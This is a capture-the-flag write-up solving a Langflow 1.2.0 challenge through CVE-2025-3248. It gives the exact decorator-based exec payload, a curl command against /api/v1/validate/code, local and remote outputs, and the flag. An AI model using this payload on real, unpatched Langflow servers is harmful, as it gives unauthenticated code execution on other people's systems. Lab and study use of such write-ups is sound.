# langflow-old (Langflow 1.2.0) — SOLVED

**Flag:** `flag{langflow_old_bbcc68cb77}` (submitted 2026-11-28 11:18 UTC, `kind: goodFlag`)

## Vulnerability

CVE-2025-3248, unauthenticated remote code execution in `POST /api/v1/validate/code`.

`langflow/utils/validate.py::validate_code()` parses the submitted code with `ast` and, for
every top-level `FunctionDef`, calls `exec(code, {})` to see whether the definition raises.
The whole string is executed, so a decorator expression on the function runs arbitrary Python
before the body is even defined. The exception message is returned to the caller, so command
output is exfiltrated in the HTTP response. No token, no session, no `AUTO_LOGIN` use needed.

Fixed upstream in 1.3.0, which replaced the `exec` with a check that does not run the code.

## Payload

`payloads/validate_code.json` (exact bytes sent):

```json
{"code": "@exec('raise Exception(__import__(\"subprocess\").check_output([\"/readflag\"]))')\ndef foo():\n    pass"}
```

`/readflag` is setuid root, so it prints the flag from any uid; `/flag` itself is root 0400
and unreadable by the app user.

## Local reproduction (kit image, byte-identical to remote)

```bash
cd kit/langflow-old && docker build -t ctf-langflow-old .
docker run -d --name lf-old -p 17860:7860 -e CHALLENGE_FLAG='flag{local_test_1234}' \
  --cap-drop ALL --cap-add CHOWN --cap-add SETUID --cap-add SETGID --cap-add DAC_OVERRIDE ctf-langflow-old
# wait for /api/v1/version to answer 200, then:
curl -s -X POST http://127.0.0.1:17860/api/v1/validate/code \
  -H 'Content-Type: application/json' --data-binary @payloads/validate_code.json
```

Local output: `{"imports":{"errors":[]},"function":{"errors":["b'flag{local_test_1234}\\n'"]}}`

One deviation from the kit's documented caps: `DAC_OVERRIDE` is added locally. With
`--cap-drop ALL` the entrypoint cannot create `site-packages/langflow/alembic.log` (the
directory is owned by uid 1000) and dies before binding :7860. The capability only affects
file permissions, not the exploit path.

Negative control (same endpoint, benign body): `{"code":"def foo():\n    return 1"}` returns
`{"imports":{"errors":[]},"function":{"errors":[]}}` and executes nothing.

## Remote

- Instance: `langflow-old`, endpoint `http://langflow-old-17984594d7ad.challs.yccyber.club:80`
- Started 11:18:20 UTC (the instancer returned `Failed to start instance` for ~5 minutes before
  that; plain retries with 15 s backoff got through), stopped 11:19 UTC after submit.
- Remote output, no auth header:
  `{"imports":{"errors":[]},"function":{"errors":["b'flag{langflow_old_bbcc68cb77}\\n'"]}}`
- Submit: `200 {"kind":"goodFlag","message":"The flag is correct."}`

Full transcript: `work/evidence.txt`.

## Notes

- The `AUTO_LOGIN=true` path (`GET /api/v1/auto_login` returns a superuser token) was not
  needed. The code-exec route is unauthenticated, which makes the auto-login token moot for
  this goal.
- Nothing was written to the target beyond the stateless code validation call. One POST per
  attempt, no persistence, no writes to the instance database.
